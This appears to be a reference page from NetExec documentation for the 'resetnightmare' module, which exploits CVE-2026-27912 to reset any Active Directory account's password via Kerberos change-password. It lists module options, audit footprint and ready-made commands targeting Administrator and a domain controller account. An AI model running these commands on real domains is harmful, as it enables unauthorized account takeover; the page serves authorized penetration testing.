# `resetnightmare`

> Exploit ResetNightmare (CVE-2026-27912) to reset any account's password via Kerberos change password

<p class="nxc-badges"><span class="nxc-badge nb-cred">Any cred</span> <span class="nxc-badge nb-ph-privilege-escalation">Privesc</span> <span class="nxc-badge nb-cat">Privilege Escalation</span> <span class="nxc-badge nb-proto">ldap</span></p>

| | |
|---|---|
| **Access tier** | You have a valid credential (domain or local, non-admin) |
| **Phase** | :material-arrow-up-bold-box: Privilege escalation / abuse |
| **Protocols** | `ldap` |
| **Requires** | `valid-cred` |
| **Produces** | <span class="nxc-badge nb-prod">config change</span> |

!!! tip "When to use it"

    Exploits the issue tracked as CVE-2026-27912 (Kerberos change-password handling) to reset a target account's password. Lab-test before use; only run against systems you are authorized to test.

!!! note "Opsec / footprint"

    Changes an account password; audit event 4723/4724 and Kerberos change-password traffic.

??? note "Module options (`-o KEY=value`)"

    ```text
    Reset any account's password by abusing the Kerberos Change Password protocol (CVE-2026-27912, ResetNightmare).
    Requires GenericWrite over a controlled account's userPrincipalName, and an unpatched DC.

    TARGET          sAMAccountName of the account whose password gets reset (append $ for a computer)
    NEW_PASSWORD    New password to set on TARGET
    UPN_USER        sAMAccountName of a controlled account you can write a userPrincipalName to (not the login account)
    UPN_PASSWORD    Cleartext password of UPN_USER
    UPN_NTHASH      NT Hash of UPN_USER

    Examples:
    netexec ldap <ip> -u <username> -p <password> -M resetnightmare -o TARGET=Administrator NEW_PASSWORD='NewPass!' UPN_USER=controlled UPN_PASSWORD='Passw0rd!'
    netexec ldap <ip> -u <username> -p <password> -M resetnightmare -o TARGET=Administrator NEW_PASSWORD='NewPass!' UPN_USER=controlled UPN_NTHASH='31d6cfe0d16ae931b73c59d7e0c089c0'
    netexec ldap <ip> -u <username> -p <password> -M resetnightmare -o TARGET=DC01$ NEW_PASSWORD='NewPass!' UPN_USER=controlled$ UPN_PASSWORD='Passw0rd!'
    ```

## Usage

```bash
nxc ldap <target> -u <user> -p <pass> -M resetnightmare
```

## See also

[`ldap` protocol](../protocols/ldap.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/resetnightmare.py` (139 lines)</small>
